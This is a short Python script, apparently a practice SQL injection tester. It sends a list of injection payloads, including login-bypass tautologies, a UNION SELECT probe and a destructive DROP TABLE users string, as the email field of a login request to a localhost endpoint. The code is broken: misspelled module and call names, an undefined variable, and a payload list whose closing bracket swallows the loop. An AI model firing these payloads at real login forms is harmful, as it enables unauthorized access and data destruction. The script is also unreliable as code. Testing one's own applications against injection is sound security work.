#run python -m pip requests for windows 
import request

url = "http://localhost/path"
header = {
    "Content-Type": "application/json"
}

payloads = [
    "admin OR '1'='1'",
    "admin;--",
    "' Union SELECT null,null--",
    "' OR 1=1--",
    "\" or \"\"=\"",
    "' DROP TABLE users;--"

for payload in payloads:
    data = {
        "email": payload,
        "password": "abacada"
    }
    response = requiest.post(url, json=data, headers=headers)
    print(f"testing payload: {payload}")
    print(f"status code: {response.status_code}")
    try:
        json_response = response.json()
        print(f"response: {json_response}")
    except:
        print("Non-json response recieved.")
    print("-"*50)

print("Test Completed")

]